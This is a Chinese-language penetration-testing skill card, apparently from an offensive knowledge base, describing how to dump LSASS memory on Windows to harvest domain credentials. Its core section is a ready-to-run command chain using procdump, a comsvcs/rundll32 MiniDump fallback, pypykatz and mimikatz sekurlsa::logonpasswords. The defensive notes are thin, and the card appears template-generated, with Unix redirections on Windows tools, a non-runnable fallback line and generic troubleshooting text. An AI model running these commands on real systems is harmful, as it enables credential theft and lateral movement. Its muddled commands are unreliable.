---
title: "LSASS 内存凭证"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "lsass,内存凭证,next-gen,ad,lsass-dump,md,内存凭证｜内网ad攻击·凭据获取阶段｜lsass,凭据获取阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/lsass-dump.md"
---

# LSASS 内存凭证

> 域：内网AD攻击 · 阶段：凭据获取 · 难度：进阶
> 定位：LSASS 内存凭证（凭据获取阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「LSASS 内存凭证」。登录会话内存=明文与哈希金矿，DA 会话狩猎的第一目标。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
procdump -ma lsass.exe out.dmp 2>/dev/null || comsvcs MiniDump（rundll32）
pypykatz lsa minidump out.dmp
mimikatz sekurlsa::logonpasswords 2>/dev/null  # 授权环境工具链
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：lsass-dump
- 用 skill_search 检索：内网
- 用 skill_search 检索：凭据获取
